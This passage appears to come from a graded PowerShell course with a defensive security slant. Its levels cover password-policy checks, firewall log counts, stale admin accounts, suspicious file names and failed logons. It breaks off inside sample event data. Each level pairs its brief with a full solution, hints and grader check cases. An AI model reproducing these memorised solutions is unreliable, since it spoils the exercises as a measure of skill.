Square brackets mean "any one of these": `[0-9]` is any digit and `[A-Z]` is any capital letter. A `^` at the start turns it round, so `[^0-9]` is anything that is **not** a digit.

## brief

Write `Test-PasswordPolicy`. It takes `-Password` and `-Banned` and returns the list of rules the password breaks, in this order:

1. `too short` (fewer than 12 characters)
2. `no uppercase`, `no lowercase`, `no digit`
3. `no symbol` (no character outside A-Z, a-z and 0-9)
4. `banned` (the password, lower-cased, is in `$Banned`)

Careful: PowerShell's `-match` **ignores case**, so `"abc" -match "[A-Z]"` is `$true`. Use `-cmatch` for case-sensitive tests.

## starter

```powershell starter
function Test-PasswordPolicy {
    param([string]$Password, [string[]]$Banned)
    $problems = @()
    if ($Password.Length -lt 12) { $problems += "too short" }
    if ($Password -notmatch "[A-Z]") { $problems += "no uppercase" }   # this one has a bug: read the brief
    # Add a line for each of the other rules, in the same order as the list.
    return $problems
}
```

## solution

```powershell solution
function Test-PasswordPolicy {
    param([string]$Password, [string[]]$Banned)
    $problems = @()
    if ($Password.Length -lt 12) { $problems += "too short" }
    if ($Password -cnotmatch "[A-Z]") { $problems += "no uppercase" }
    if ($Password -cnotmatch "[a-z]") { $problems += "no lowercase" }
    if ($Password -notmatch "[0-9]") { $problems += "no digit" }
    if ($Password -notmatch "[^A-Za-z0-9]") { $problems += "no symbol" }
    if ($Banned -contains $Password.ToLower()) { $problems += "banned" }
    return $problems
}
```

```powershell tail
$banned = @("password123!", "winter2025!", "letmein")
foreach ($pw in @("Tr0ub4dor&3xyz", "short1!", "alllowercase123!", "ALLUPPER123!", "NoDigitsHere!!", "NoSymbols12345", "Password123!", "Winter2025!")) {
    $result = @(Test-PasswordPolicy -Password $pw -Banned $banned)
    if ($result.Count) { "$pw -> $($result -join ', ')" } else { "$pw -> ok" }
}
```

## hints

- `-cnotmatch "[A-Z]"` is true when there is no upper-case letter at all.
- `[^A-Za-z0-9]` matches any character that is not a letter or digit.
- `$Banned -contains $Password.ToLower()` checks the list.

## debrief

Case-insensitive defaults (`-eq`, `-match`, `-like`, `-contains`) are friendly for admins and a trap in security code: a check meant to block `Admin` also blocks `admin`, and one meant to require an upper-case letter passes without one. Reach for the `c` versions whenever case is part of the rule.

## check

- case main: Checks every password
- require /cnotmatch|cmatch/: Use a case-sensitive operator (-cmatch or -cnotmatch) for the letter checks.

@@@ level ps-53
title: Try, try again
act: 2
concepts: while loops, counters
read: ps-loops

## learn

`foreach` goes through a list. `while` keeps going **for as long as a test is true**. Use it when you do not know how many times you will need.

```powershell run
$water = 10
while ($water -gt 0) {
    "$water litres left"
    $water = $water - 4
}
"empty"
```

Something inside the loop has to change, or it never ends. Here, `$water` gets smaller each time.

## brief

`Get-DoublingTime` works out how long an outbreak takes to reach every machine. One machine is infected at the start, and the number **doubles** every hour, but can never be more than `$Total`.

Return a line for each hour until every machine is infected. For `16`:

```text
hour 1: 2
hour 2: 4
hour 3: 8
hour 4: 16
```

## starter

```powershell starter
function Get-DoublingTime {
    param([int]$Total)
    $infected = 1
    $hour = 0

    # While infected is less than the total: add an hour, double, and write a line.
}
```

## solution

```powershell solution
function Get-DoublingTime {
    param([int]$Total)
    $infected = 1
    $hour = 0

    while ($infected -lt $Total) {
        $hour++
        $infected = $infected * 2
        if ($infected -gt $Total) { $infected = $Total }
        "hour ${hour}: $infected"
    }
}
```

```powershell tail
Get-DoublingTime 16
"---"
Get-DoublingTime 100
"---"
@(Get-DoublingTime 1).Count
```

## hints

- The loop is `while ($infected -lt $Total) { ... }`.
- If doubling takes you past the total, set `$infected` to the total.
- In text, write `${hour}:` with curly brackets. Without them, PowerShell thinks the colon is part of the name.

## debrief

100 machines take 7 hours, and 100,000 would take only 17. That is why cutting a network off early is worth more than cutting it off well.

## check

- case main: 16, 100 and a single machine
- require /\b(while|do|for)\b/i: Use a loop.

@@@ level ps-54
title: Straight columns
act: 2
concepts: -f, format strings
read: ps-strings

## learn

The `-f` operator fills the gaps in a piece of text. `{0}` is the first value after it, and `{1}` is the second.

```powershell run
"{0} costs {1}" -f "tea", 2
"{0,-8}|{1,4}" -f "tea", 2
"{0,-8}|{1,4}" -f "coffee", 13
"{0:D3} {1:N1}" -f 7, 2.25
```

A number after a comma sets the width: `-8` starts on the left, and `4` is pushed to the right. After a colon comes the style. `D3` is at least three digits, and `N1` has one decimal place.

## brief

Each line of `disks.csv` has a server, its size and how much is used. Print a table: the server on the left in **10** characters, then the share that is used, on the right in **6**, with one decimal place and a percent sign after it:

```text
web01       50.0%
db02        81.3%
```

## files

```file disks.csv
Server,Size,Used
web01,200,100
db02,150,122
```

```file disks.csv case=full
Server,Size,Used
mail01,80,80
backup,3000,10
```

## starter

```powershell starter
foreach ($disk in Import-Csv disks.csv) {
    $share = [int]$disk.Used / [int]$disk.Size * 100
    "$($disk.Server) $share%"
}
```

## solution

```powershell solution
foreach ($disk in Import-Csv disks.csv) {
    $share = [int]$disk.Used / [int]$disk.Size * 100
    "{0,-10}{1,6:N1}%" -f $disk.Server, $share
}
```

## hints

- The sum is done. Only the last line needs to change.
- A gap can have a width **and** a style: `{1,6:N1}`.
- Put it together: `"{0,-10}{1,6:N1}%" -f $disk.Server, $share`

## debrief

`Import-Csv` gives you text, even for numbers. That is why the sum starts with `[int]`.

## check

- case main: Two servers
- case full: Completely full, and almost empty

@@@ level ps-21
title: Watch rota
act: 2
concepts: for, foreach, %, format strings
read: ps-basics, ps-strings

## learn

A `for` loop can count. In the brackets, say where to start, when to stop and how to move on.

```powershell run
$seats = "left", "middle", "right"
for ($i = 0; $i -lt 5; $i++) {
    "person $i sits on the $($seats[$i % 3])"
}
"{0:D2}:{1:D2}" -f 7, 5
```

`%` gives the remainder of a division. `$i % 3` goes 0, 1, 2, 0, 1 and so on, so it walks round a list of three for ever.

`"{0:D2}" -f 7` gives `07`: at least two digits.

## brief

Three analysts share the night. Write `Get-Rota -Names <string[]> -Hours <int>`. It returns one line per hour, taking the names in turn and starting again when they run out:

```text
00:00 ana
01:00 ben
02:00 cat
03:00 ana
```

The hour is always two digits. Add ` (handover)` to every fourth line: the 4th, 8th and so on.

## starter

```powershell starter
function Get-Rota {
    param([string[]]$Names, [int]$Hours)
    foreach ($name in $Names) {
        "00:00 $name"
    }
}
```

## solution

```powershell solution
function Get-Rota {
    param([string[]]$Names, [int]$Hours)
    for ($hour = 0; $hour -lt $Hours; $hour++) {
        $line = "{0:D2}:00 {1}" -f $hour, $Names[$hour % $Names.Count]
        if (($hour + 1) % 4 -eq 0) { $line += " (handover)" }
        $line
    }
}
```

```powershell tail
Get-Rota -Names "ana", "ben", "cat" -Hours 9
"---"
Get-Rota -Names "solo" -Hours 2
"---"
@(Get-Rota -Names "ana" -Hours 0).Count
```

## hints

- `for ($hour = 0; $hour -lt $Hours; $hour++)` counts from 0.
- `$hour % $Names.Count` goes 0, 1, 2, 0, 1, 2. Use it as the position in the list.
- `"{0:D2}" -f 7` gives `07`.
- A value on a line of its own is returned. There is no need for `return`.

## debrief

The remainder operator is how you go round and round a list: rotas, load balancing and repeating keys all use it. You will meet the last of those in the malware lab.

## check

- case main: Three names, one name and no hours

@@@ level ps-55
title: Only what you need
act: 2
concepts: [pscustomobject], Select-Object, new columns
read: ps-objects, ps-pipeline

## learn

You can make your own objects with `[pscustomobject]`. Return those from a function instead of text, and other commands can sort and filter them.

```powershell run
$pets = @(
    [pscustomobject]@{ Name = "Tom"; Age = 4 }
    [pscustomobject]@{ Name = "Rex"; Age = 11 }
)
$old = $pets | Where-Object { $_.Age -gt 5 }
$old.Name
$pets | Sort-Object Age -Descending | ForEach-Object { "$($_.Name) is $($_.Age)" }
```

## brief

`Get-Process` gives far more than you need. Write `Get-MemoryUse`. For each process, it returns an object with two properties:

- `Name`: the process name
- `MB`: the `WorkingSet64` in megabytes, as a whole number

Return them **biggest first**. `1MB` is a number that PowerShell knows, and `[math]::Round()` gets rid of the decimals.

## files

```file /host/ps/Get-Process.json
[
  {"Id": 812, "ProcessName": "svchost", "WorkingSet64": 20971520},
  {"Id": 4120, "ProcessName": "chrome", "WorkingSet64": 524812345},
  {"Id": 991, "ProcessName": "notepad", "WorkingSet64": 7340032}
]
```

## starter

```powershell starter
function Get-MemoryUse {
    foreach ($process in Get-Process) {
        "$($process.ProcessName) $($process.WorkingSet64)"
    }
}
```

## solution

```powershell solution
function Get-MemoryUse {
    $rows = foreach ($process in Get-Process) {
        [pscustomobject]@{
            Name = $process.ProcessName
            MB   = [math]::Round($process.WorkingSet64 / 1MB)
        }
    }
    $rows | Sort-Object MB -Descending
}
```

```powershell tail
foreach ($row in Get-MemoryUse) { "$($row.Name): $($row.MB) MB" }
"most: $((Get-MemoryUse)[0].Name)"
```

## hints

- Inside the loop, write `[pscustomobject]@{ Name = ...; MB = ... }`.
- The size is `[math]::Round($process.WorkingSet64 / 1MB)`.
- Catch the loop's output with `$rows = foreach ...`, then pipe `$rows` to `Sort-Object MB -Descending`.

## debrief

Text is the end of the road. Objects can go on to be sorted, saved with `Export-Csv` or compared with yesterday's.

## check

- case main: Three processes

@@@ level ps-22
title: Sort by kind
act: 2
concepts: switch, -Wildcard, -Regex, default
read: ps-switch

## learn

`switch` tests one value against many patterns. It does **not** stop at the first match, so add `break` when you want one answer.

```powershell run
foreach ($pet in "Tom.cat", "rex.dog", "ann") {
    switch -Wildcard ($pet) {
        "*.cat" { "$pet purrs"; break }
        "*.dog" { "$pet barks"; break }
        default { "$pet says hello" }
    }
}
```

`-Regex` uses patterns instead of wildcards: `'\.(cat|dog)$'` is a real dot, then either word, at the very end. Put the most particular test first.

## brief

Write `Get-FileKind`, which takes a file name and returns:

- `suspicious` for a document name followed by a script or program ending: `.pdf`, `.docx` or `.xlsx`, then `.exe`, `.ps1`, `.js` or `.vbs`
- `script` for `.ps1`, `.js` or `.vbs`
- `program` for `.exe` or `.dll`
- `document` for `.pdf`, `.docx` or `.xlsx`
- `other` for the rest

Use `switch`, and return exactly **one** word.

## starter

```powershell starter
function Get-FileKind {
    param([string]$Name)
    switch -Wildcard ($Name) {
        "*.ps1" { "script" }
        "*.pdf*" { "document" }
    }
}
```

## solution

```powershell solution
function Get-FileKind {
    param([string]$Name)
    switch -Regex ($Name) {
        '\.(pdf|docx|xlsx)\.(exe|ps1|js|vbs)$' { "suspicious"; break }
        '\.(ps1|js|vbs)$' { "script"; break }
        '\.(exe|dll)$' { "program"; break }
        '\.(pdf|docx|xlsx)$' { "document"; break }
        default { "other" }
    }
}
```

```powershell tail
foreach ($name in "report.pdf", "Report.PDF.exe", "setup.exe", "deploy.ps1", "rota.xlsx.js", "notes.txt", "pdf", "a.pdf.txt") {
    "$name -> $(@(Get-FileKind $name) -join '+')"
}
```

## hints

- `switch` tests **every** branch unless you write `break`. Two matches give two results.
- `switch -Regex` lets one pattern cover several endings: `'\.(exe|dll)$'`.
- Put the most specific test first.
- `default` runs only when nothing else matched.

## debrief

Falling through to the next match surprises people who know `switch` from other languages. Leave out `break` only when you want every match, such as adding labels to an alert.

## check

- case main: Eight file names
- require /switch/: Use a switch statement.

@@@ level ps-56
title: Good manners
act: 2
concepts: param, defaults, [switch], Mandatory
read: ps-functions, ps-validation

## learn

A good function says what it needs. In `param( )`, a parameter can have a type and a **default**. A `[switch]` is off unless you mention it.

```powershell run
function Get-Order {
    param(
        [string]$Drink,
        [string]$Size = "small",
        [switch]$Sugar
    )
    $text = "$Size $Drink"
    if ($Sugar) { $text += " with sugar" }
    $text
}
Get-Order -Drink "tea"
Get-Order -Drink "tea" -Size "large"
Get-Order -Drink "coffee" -Sugar
```

Write `[Parameter(Mandatory)]` before a parameter that people must give.

## brief

Write `Format-Alert` with these parameters:

- `-HostName`: text, and it must be given
- `-Level`: text, `info` unless given
- `-Count`: a whole number, 1 unless given
- `-Loud`: a switch

It returns `[INFO] web01`, with the level in capitals. Add ` (x3)` when the count is more than 1. With `-Loud`, add `!!!` to the very end.

## starter

```powershell starter
function Format-Alert {
    param([string]$HostName)
    "[INFO] $HostName"
}
```

## solution

```powershell solution
function Format-Alert {
    param(
        [Parameter(Mandatory)][string]$HostName,
        [string]$Level = "info",
        [int]$Count = 1,
        [switch]$Loud
    )
    $text = "[$($Level.ToUpper())] $HostName"
    if ($Count -gt 1) { $text += " (x$Count)" }
    if ($Loud) { $text += "!!!" }
    $text
}
```

```powershell tail
Format-Alert -HostName "web01"
Format-Alert -HostName "web01" -Level "high" -Loud
Format-Alert -Count 3 -HostName "db02"
Format-Alert "db02" "low" 2 -Loud
```

## hints

- Give each parameter its own line in `param( )`, with a comma after all but the last.
- `$Level.ToUpper()` makes capitals. Inside text, it needs `$( )` round it.
- Build the text in steps, with `+=`.

## debrief

Because the parameters have names, nobody has to remember their order. `Format-Alert -Count 3 -HostName db02` explains itself.

## check

- case main: Four different calls
- require /\[switch\]/i: Make -Loud a switch.

@@@ level ps-57
title: Before and after
act: 2
concepts: Compare-Object, SideIndicator
read: ps-collections, ps-pipeline

## learn

`Compare-Object` compares two lists. It returns only the differences, and an arrow that says which list each one is in.

```powershell run
$mine = "tea", "milk", "jam"
$yours = "milk", "rice"

foreach ($item in Compare-Object $mine $yours) {
    "$($item.InputObject) $($item.SideIndicator)"
}
```

`<=` means it is only in the first list, and `=>` means it is only in the second. Things that are in both are left out.

## brief

`before.txt` and `after.txt` list the programs on a computer, in no special order. Print what was added and then what was removed, each group in alphabetical order:

```text
added: QuickSupport
removed: Defender Agent
```

If they are the same, print `no changes`.

## files

```file before.txt
Office
Defender Agent
Browser
```

```file after.txt
Browser
Office
QuickSupport
```

```file before.txt case=many
Zip
Atlas
Browser
```

```file after.txt case=many
Browser
Viewer
Backup
```

```file before.txt case=same
Office
Browser
```

```file after.txt case=same
Browser
Office
```

## starter

```powershell starter
$before = Get-Content before.txt
$after = Get-Content after.txt

Compare-Object $before $after
```

## solution

```powershell solution
$before = Get-Content before.txt
$after = Get-Content after.txt

$changes = @(Compare-Object $before $after | Sort-Object InputObject)
if ($changes.Count -eq 0) { "no changes" }
foreach ($change in $changes) {
    if ($change.SideIndicator -eq "=>") { "added: $($change.InputObject)" }
}
foreach ($change in $changes) {
    if ($change.SideIndicator -eq "<=") { "removed: $($change.InputObject)" }
}
```

## hints

- Keep the result in a variable, inside `@( )` so that you can count it.
- `=>` is only in the second list, so it was added.
- Go through the changes twice: once for what was added, and once for what was removed.

## debrief

A remote control tool arrives and the antivirus goes. Neither proves anything alone. On the same day, they are worth a phone call.

## check

- case main: One in, one out
- case many: Two of each
- case same: Same list, different order

@@@ level ps-23
title: Expect trouble
act: 2
concepts: try, catch, finally, throw
read: ps-errors

## learn

`throw` stops with an error of your own. `try` runs something that might fail, `catch` deals with it, and `finally` runs **whatever happens**.

```powershell run
function Get-Half([int]$n) {
    if ($n % 2 -ne 0) { throw "$n is odd" }
    $n / 2
}
foreach ($n in 8, 7) {
    try { "half is $(Get-Half $n)" }
    catch { "problem: $($_.Exception.Message)" }
    finally { "tried $n" }
}
```

In `catch`, `$_` is the error. The loop carries on, because each problem is caught inside it.

## brief

Write `Read-Port -Text <string>`:

- return the number if the text is a whole number from 1 to 65535
- otherwise **throw** the message `bad port: '<text>'`

Then write `Get-PortReport -Items <string[]>`. For each item, print `ok <port>` or the error message, and after **every** item print `checked`, whatever happened. One bad item must not stop the rest.

## starter

```powershell starter
function Read-Port {
    param([string]$Text)
    return [int]$Text
}

function Get-PortReport {
    param([string[]]$Items)
    foreach ($item in $Items) {
        "ok $(Read-Port -Text $item)"
        "checked"
    }
}
```

## solution

```powershell solution
function Read-Port {
    param([string]$Text)
    $port = 0
    if (-not [int]::TryParse($Text, [ref]$port) -or $port -lt 1 -or $port -gt 65535) {
        throw "bad port: '$Text'"
    }
    return $port
}

function Get-PortReport {
    param([string[]]$Items)
    foreach ($item in $Items) {
        try {
            "ok $(Read-Port -Text $item)"
        }
        catch {
            $_.Exception.Message
        }
        finally {
            "checked"
        }
    }
}
```

```powershell tail
Get-PortReport -Items "443", "http", "0", "", "65535", "65536"
try { Read-Port -Text "nope" } catch { "caught: $_" }
(Read-Port -Text "22") + 1
```

## hints

- `[int]""` is `0`, not an error, so the range check has to catch it.
- `[int]"http"` throws, but with the wrong message. Either catch it, or test with `[int]::TryParse($Text, [ref]$port)`.
- Inside `catch`, `$_` is the error and `$_.Exception.Message` its text.
- `finally` always runs, on success and on failure.

## debrief

Many cmdlets report problems without stopping, and `catch` never sees those. Add `-ErrorAction Stop` to turn such an error into one that you can catch.

## check

- case main: Good, bad and borderline ports
- require /\bfinally\b/: Use finally for the line that must always print.

@@@ level ps-58
title: How long ago?
act: 2
concepts: [datetime], subtracting dates, .Days
read: ps-dates

## learn

`[datetime]` turns text into a real date. Take one date from another and you get a length of time.

```powershell run
$start = [datetime]"2025-03-01"
$end = [datetime]"2025-03-14 12:00"

$gap = $end - $start
$gap.Days
$gap.TotalHours
$start.AddDays(7).ToString("yyyy-MM-dd")
$end -gt $start
```

`Days` is the whole days only. `TotalHours` is the entire length, in hours. Dates can be compared like numbers.

## brief

Passwords should change every **90 days**. For each user in `users.csv`, work out how old their password is on **14 March 2025**. Print the ones **over** 90 days, oldest first:

```text
svc_backup 743 days
ana 104 days
```

## files

```file users.csv
Name,PasswordSet
ana,2024-11-30
ben,2025-02-01
svc_backup,2023-03-02
```

```file users.csv case=edges
Name,PasswordSet
cat,2024-12-14
dan,2024-12-13
eve,2025-03-14
fay,2024-02-29
```

## starter

```powershell starter
$today = [datetime]"2025-03-14"

foreach ($user in Import-Csv users.csv) {
    "$($user.Name) $($user.PasswordSet)"
}
```

## solution

```powershell solution
$today = [datetime]"2025-03-14"

$old = foreach ($user in Import-Csv users.csv) {
    $days = ($today - [datetime]$user.PasswordSet).Days
    if ($days -gt 90) {
        [pscustomobject]@{ Name = $user.Name; Days = $days }
    }
}
$old | Sort-Object Days -Descending | ForEach-Object { "$($_.Name) $($_.Days) days" }
```

## hints

- The age is `($today - [datetime]$user.PasswordSet).Days`.
- To sort at the end, make an object for each old password instead of printing it straight away.
- Then sort by `Days` with `-Descending`, and print.

## debrief

Look at who is at the top. Service accounts are often forgotten, and often powerful. Many experts now say people should change a password only when it may have leaked, but an old one on a service account is still worth finding.

## check

- case main: Three accounts
- case edges: Exactly 90 days, and a leap year

@@@ level ps-24
title: All the way down
act: 2
concepts: recursion, hashtables, -is
read: ps-recursion, ps-collections

## learn

A **recursive** function calls itself on a smaller part of the problem.

```powershell run
function Get-Total($box) {
    $total = 0
    foreach ($key in $box.Keys) {
        if ($box[$key] -is [hashtable]) { $total += Get-Total $box[$key] }
        else { $total += $box[$key] }
    }
    $total
}
Get-Total @{ pens = 3; tin = @{ keys = 2; bag = @{ coins = 5 } } }
```

`-is [hashtable]` asks whether a value is another box. If so, the same function counts what is in it. If not, it stops there.

## brief

Settings often come as hashtables inside hashtables. Write `Get-FlatSetting -Settings <hashtable>`. It returns one line per value, with the path joined by dots, in alphabetical order at each level:

```text
log.level = info
server.port = 443
```

- the depth can be anything, so the function should call itself
- a list prints as its items joined with commas
- an empty hashtable prints `<path> = (empty)`

## starter

```powershell starter
function Get-FlatSetting {
    param([hashtable]$Settings, [string]$Prefix = "")
    foreach ($key in $Settings.Keys) {
        "$key = $($Settings[$key])"
    }
}
```

## solution

```powershell solution
function Get-FlatSetting {
    param([hashtable]$Settings, [string]$Prefix = "")
    foreach ($key in ($Settings.Keys | Sort-Object)) {
        $value = $Settings[$key]
        $path = "$Prefix$key"
        if ($value -is [hashtable]) {
            if ($value.Count -eq 0) { "$path = (empty)" }
            else { Get-FlatSetting -Settings $value -Prefix "$path." }
        }
        else {
            "$path = $($value -join ',')"
        }
    }
}
```

```powershell tail
Get-FlatSetting -Settings @{
    server = @{ port = 443; name = "web01"; tls = @{ min = "1.2"; ciphers = @("a", "b") } }
    log    = @{ level = "info" }
    debug  = $false
    extra  = @{}
}
"---"
Get-FlatSetting -Settings @{ a = @{ b = @{ c = @{ d = 1 } } } }
```

## hints

- `$value -is [hashtable]` tells you when to go deeper.
- Pass the path so far as `-Prefix`, with a dot on the end.
- Hashtables keep no order. Sort the keys.
- `$value -join ','` works on one value as well as on a list.

## debrief

Each call handles one level and hands the rest to itself. The base case is a plain value. Flat paths like these make two nested settings files easy to compare.

## check

- case main: Four levels, a list and an empty branch

@@@ level ps-25
title: Queue and stack
act: 2
concepts: Queue, Stack, Push, Enqueue
read: ps-structures

## learn

A **stack** is a pile: you take off the last thing you put on. A **queue** is a line of people: the first to arrive is served first.

```powershell run
$pile = [System.Collections.Generic.Stack[string]]::new()
$pile.Push("blue"); $pile.Push("red")
$pile.Pop()

$line = [System.Collections.Generic.Queue[string]]::new()
$line.Enqueue("ana"); $line.Enqueue("ben")
$line.Dequeue()
"$($pile.Count) plate, $($line.Count) person"
```

Brackets match like a stack: the last one opened is the first to close. A queue finds the **shortest** way through a network, because it visits everything one step away before anything two steps away.

## brief

Two helpers, each built on the right structure.

`Test-Bracket -Text <string>` returns `$true` if every `(`, `[` and `{` is closed by the right partner in the right order. Ignore other characters.

`Get-HopCount -Links <hashtable> -From <string> -To <string>` returns the **fewest** hops between two machines, or `-1` if there is no way through. `$Links["a"]` lists the machines that `a` can reach. Links can form loops.

## starter

```powershell starter
function Test-Bracket {
    param([string]$Text)
    $stack = [System.Collections.Generic.Stack[string]]::new()
    return $true
}

function Get-HopCount {
    param([hashtable]$Links, [string]$From, [string]$To)
    $queue = [System.Collections.Generic.Queue[string]]::new()
    return -1
}
```

## solution

```powershell solution
function Test-Bracket {
    param([string]$Text)
    $pairs = @{ ")" = "("; "]" = "["; "}" = "{" }
    $stack = [System.Collections.Generic.Stack[string]]::new()
    foreach ($char in $Text.ToCharArray()) {
        $c = [string]$char
        if ($pairs.Values -contains $c) { $stack.Push($c) }
        elseif ($pairs.ContainsKey($c)) {
            if ($stack.Count -eq 0 -or $stack.Pop() -ne $pairs[$c]) { return $false }
        }
    }
    return $stack.Count -eq 0
}

function Get-HopCount {
    param([hashtable]$Links, [string]$From, [string]$To)
    $hops = @{ $From = 0 }
    $queue = [System.Collections.Generic.Queue[string]]::new()
    $queue.Enqueue($From)
    while ($queue.Count -gt 0) {
        $here = $queue.Dequeue()
        if ($here -eq $To) { return $hops[$here] }
        foreach ($next in $Links[$here]) {
            if (-not $hops.ContainsKey($next)) {
                $hops[$next] = $hops[$here] + 1
                $queue.Enqueue($next)
            }
        }
    }
    return -1
}
```

```powershell tail
foreach ($text in "(a -eq 1)", "@{ a = @(1, 2) }", "(]", "(()", "())", "") { "'$text' $(Test-Bracket $text)" }
$links = @{
    laptop = @("print01", "files01")
    print01 = @("laptop", "files01")
    files01 = @("app01")
    app01 = @("dc01", "laptop")
}
Get-HopCount -Links $links -From "laptop" -To "dc01"
Get-HopCount -Links $links -From "laptop" -To "laptop"
Get-HopCount -Links $links -From "dc01" -To "laptop"
```

## hints

- A stack gives back the newest item (`Push`, `Pop`). A queue gives back the oldest (`Enqueue`, `Dequeue`).
- Popping an empty stack is an error, so check `$stack.Count` first.
- Turn each character into text with `[string]$char` before you look it up.
- For the hops, keep a hashtable of machine to distance. It also tells you where you have been.

## debrief

A stack goes deep and a queue spreads out evenly. That is why the queue finds the shortest route: every machine one hop away is handled before any that is two hops away.

## check

- case main: Brackets and routes

@@@ level ps-07
title: Firewall drops
act: 3
concepts: Get-Content, -split, Group-Object, calculated sort
read: ps-strings, ps-collections, windows-firewall

## brief

The Windows Firewall log, `pfirewall.log`, is space-separated with a `#Fields:` header. Count the **DROP** lines per destination port and protocol and print them, most drops first (ties by port number):

```text
445/TCP 4
3389/TCP 2
```

Skip the `#` header lines. The columns are listed in the `#Fields:` line: `dst-port` is the 8th field.

## files

```file pfirewall.log
#Version: 1.5
#Software: Microsoft Windows Firewall
#Time Format: Local
#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path
2025-03-14 02:10:01 DROP TCP 203.0.113.9 10.0.4.15 51544 445 52 S 3871 0 64240 - - - RECEIVE
2025-03-14 02:10:02 DROP TCP 203.0.113.9 10.0.4.15 51545 3389 52 S 3872 0 64240 - - - RECEIVE
2025-03-14 02:10:04 ALLOW TCP 10.0.4.15 10.0.9.3 50110 443 0 - - - - - - - SEND
2025-03-14 02:10:05 DROP TCP 198.51.100.23 10.0.4.15 40022 445 52 S 3873 0 64240 - - - RECEIVE
2025-03-14 02:10:07 DROP UDP 198.51.100.23 10.0.4.15 40023 137 78 - - - - - - - RECEIVE
2025-03-14 02:10:09 DROP TCP 198.51.100.23 10.0.4.15 40024 445 52 S 3874 0 64240 - - - RECEIVE
2025-03-14 02:10:11 DROP TCP 203.0.113.9 10.0.4.15 51546 3389 52 S 3875 0 64240 - - - RECEIVE
2025-03-14 02:10:15 DROP TCP 203.0.113.9 10.0.4.15 51547 445 52 S 3876 0 64240 - - - RECEIVE
```

```file pfirewall.log case=ties
#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path
2025-03-15 03:00:01 DROP TCP 192.0.2.7 10.0.4.15 1 5985 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:02 DROP TCP 192.0.2.7 10.0.4.15 2 22 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:03 DROP TCP 192.0.2.7 10.0.4.15 3 5985 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:04 DROP TCP 192.0.2.7 10.0.4.15 4 22 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:05 DROP TCP 192.0.2.7 10.0.4.15 5 135 52 S 1 0 64240 - - - RECEIVE
2025-03-15 03:00:06 DROP UDP 192.0.2.7 10.0.4.15 6 135 52 - - - - - - - RECEIVE
```

## starter

```powershell starter
$drops = foreach ($line in Get-Content pfirewall.log) {
    if ($line.StartsWith("#")) { continue }
    $fields = $line -split " "
    # Output "<port>/<protocol>" for DROP lines.
}

# Group them, then print the counts.
```

## solution

```powershell solution
$drops = foreach ($line in Get-Content pfirewall.log) {
    if ($line.StartsWith("#")) { continue }
    $fields = $line -split " "
    if ($fields[2] -eq "DROP") {
        [pscustomobject]@{ Key = "$($fields[7])/$($fields[3])"; Port = [int]$fields[7] }
    }
}

$drops |
    Group-Object Key |
    Sort-Object @{ Expression = "Count"; Descending = $true }, @{ Expression = { $_.Group[0].Port } }, Name |
    ForEach-Object { "$($_.Name) $($_.Count)" }
```

## hints

- Arrays count from 0, so the 8th field is `$fields[7]`, the action is `$fields[2]` and the protocol `$fields[3]`.
- `Group-Object` collects equal values; each group has a `Name` and a `Count`.
- Sorting by the group name as text puts `22` after `135`. Keep the port as an `[int]` (a small `[pscustomobject]` per drop works well) and sort ties by it.

## debrief

Inbound drops on 445 (SMB) and 3389 (RDP) from the internet are background noise for any exposed host, but the same drops from an **internal** address mean something inside is scanning. Port 5985 is WinRM, a favourite for lateral movement.

## check

- case main: The sample log
- case ties: Equal counts

@@@ level ps-08
title: Stale admins
act: 3
concepts: Import-Csv, [datetime], date arithmetic, -join
read: ps-csv, ps-dates

## brief

An access review in PowerShell: `users.csv` lists every account. For each **admin**, flag:

- `stale (N days)`: last logon more than 90 days ago (`Get-Date` is fixed at 14 March 2025, 09:30)
- `no MFA`: the `MfaEnabled` column is `False`

Print one line per admin with a problem, in file order:

```text
mbrooks: stale (174 days)
svc_backup: stale (365 days), no MFA
```

If every admin is fine, print `All admin accounts look healthy`.

## files

```file users.csv
SamAccountName,Role,LastLogon,MfaEnabled
ana,analyst,2025-03-13,True
mbrooks,admin,2024-09-21,True
jlee,admin,2025-03-01,True
svc_backup,admin,2024-03-14,False
raj,analyst,2024-01-02,False
okafor,admin,2025-02-10,True
```

```file users.csv case=edge
SamAccountName,Role,LastLogon,MfaEnabled
exactly90,admin,2024-12-14,True
day91,admin,2024-12-13,True
nomfa,Admin,2025-03-14,False
```

```file users.csv case=healthy
SamAccountName,Role,LastLogon,MfaEnabled
jlee,admin,2025-03-01,True
```

## starter

```powershell starter
$today = Get-Date

foreach ($row in Import-Csv users.csv) {
    # $row.SamAccountName, $row.Role, $row.LastLogon, $row.MfaEnabled are all strings.
}
```

## solution

```powershell solution
$today = Get-Date
$found = $false

foreach ($row in Import-Csv users.csv) {
    if ($row.Role -ne "admin") { continue }
    $problems = @()
    $age = ($today - [datetime]$row.LastLogon).Days
    if ($age -gt 90) { $problems += "stale ($age days)" }
    if ($row.MfaEnabled -eq "False") { $problems += "no MFA" }
    if ($problems.Count) {
        $found = $true
        "$($row.SamAccountName): $($problems -join ', ')"
    }
}

if (-not $found) { "All admin accounts look healthy" }
```

## hints

- `Import-Csv` turns each row into an object whose properties are the column names; every value is a string.
- `[datetime]"2024-09-21"` converts the text; subtracting two dates gives a `TimeSpan`, and `.Days` is the whole days.
- `"False"` is a non-empty string, so `if ($row.MfaEnabled)` is always true. Compare with `-eq "False"` instead.
- `-ne "admin"` ignores case, so `Admin` counts as an admin.

## debrief

The `"False"` trap (any non-empty string is truthy) catches out experienced PowerShell users: CSV, registry and many APIs hand back text, not booleans. Convert or compare explicitly.

## check

- case main: The sample export
- case edge: Exactly 90 days and mixed case
- case healthy: Nothing to flag

@@@ level ps-09
title: Failed logons
act: 3
concepts: Get-WinEvent, -FilterHashtable, regex, Group-Object
read: ps-events, windows-events

## brief

Count failed logons (**event 4625** in the **Security** log) per target account, most first (ties by name):

```text
Administrator: 3 failed logons
deploy: 2 failed logons
```

Use `Get-WinEvent -FilterHashtable @{ LogName = "Security"; Id = 4625 }`: filtering at the source is much faster than piping every event to `Where-Object`.

Each event's `Message` has **two** `Account Name:` lines: the first is the *Subject* (the process reporting it, usually `-`), the second is the account that failed. Run the starter to see one.

## files

```file /host/ps/Get-WinEvent.json
[
